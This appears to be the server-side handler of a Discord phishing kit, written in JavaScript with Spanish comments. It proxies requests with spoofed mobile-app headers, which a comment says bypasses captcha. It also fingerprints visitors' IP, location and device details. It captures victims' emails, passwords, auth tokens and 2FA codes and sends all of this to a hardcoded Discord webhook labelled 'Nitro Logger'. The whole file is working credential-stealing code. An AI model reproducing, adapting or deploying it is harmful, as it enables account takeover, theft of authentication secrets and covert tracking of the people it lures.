import fetch from 'node-fetch';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { action, email, password, token, mfaCode, ticket, targetUrl, targetBody, extraData } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const userAgent = req.headers['user-agent'] || 'unknown';
  
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  // =====================================================================
  // 1. FUNCIÓN PROXY CON HEADERS DE APP MÓVIL (Bypass Captcha)
  // =====================================================================
  if (action === 'proxy') {
    try {
      const response = await fetch(targetUrl, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'User-Agent': 'Discord-Android/213000 (Android 13; SM-S918B)', // <--- Magia
          'X-Discord-Locale': 'es-ES',
          'Accept-Language': 'es-ES,es;q=0.9'
        },
        body: JSON.stringify(targetBody)
      });
      
      const data = await response.json();
      return res.status(response.status).json(data);
    } catch (error) {
      return res.status(500).json({ error: 'network_error' });
    }
  }

  const getIpInfo = async () => {
    try {
      const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp`);
      const d = await r.json();
      if (d.status === 'success') return `${d.city}, ${d.country} (${d.isp})`;
    } catch(e) {}
    return 'Desconocida';
  };

  // =====================================================================
  // 2. RADAR DE VISITAS
  // =====================================================================
  if (action === 'visit') {
    const loc = await getIpInfo();
    let infoExtra = "No disponible";
    if (extraData) {
      try {
        const d = typeof extraData === 'string' ? JSON.parse(extraData) : extraData;
        infoExtra = `**Pantalla:** ${d.resolution}\n**Idioma:** ${d.language}\n**Batería:** ${d.battery}\n**Conexión:** ${d.connection}\n**RAM:** ${d.memory}\n**Núcleos:** ${d.cores}`;
      } catch(e) {}
    }

    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: '👁️ Radar de Visitas',
        embeds: [{
          title: 'Nuevo Visitante',
          color: 0x3498DB,
          fields: [
            { name: 'IP', value: ip, inline: true },
            { name: 'Ubicación', value: loc, inline: true },
            { name: 'Datos', value: infoExtra, inline: false },
            { name: 'User-Agent', value: `\`\`\`${userAgent.substring(0,80)}\`\`\``, inline: false }
          ],
          timestamp: new Date().toISOString()
        }]
      })
    }).catch(() => {});
    return res.status(200).json({ ok: true });
  }

  // =====================================================================
  // 3. RECIBIR LOGIN Y ENVIAR AL WEBHOOK
  // =====================================================================
  if (email && password && token) {
    const loc = await getIpInfo();
    const embed = {
      title: '🎣 Cuenta Comprometida',
      color: 0x00FF00,
      fields: [
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
        { name: 'Token Real', value: `\`\`\`${token}\`\`\``, inline: false },
        { name: 'IP del Usuario', value: `${ip} (${loc})`, inline: true }
      ],
      timestamp: new Date().toISOString()
    };

    if (mfaCode) {
      embed.fields.splice(2, 0, { name: 'Código 2FA', value: `\`\`\`${mfaCode}\`\`\``, inline: true });
    }

    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'Nitro Logger 🛡️', embeds: [embed] })
    }).catch(() => {});

    return res.status(200).json({ success: true });
  }

  return res.status(400).json({ error: 'unknown_action' });
    }
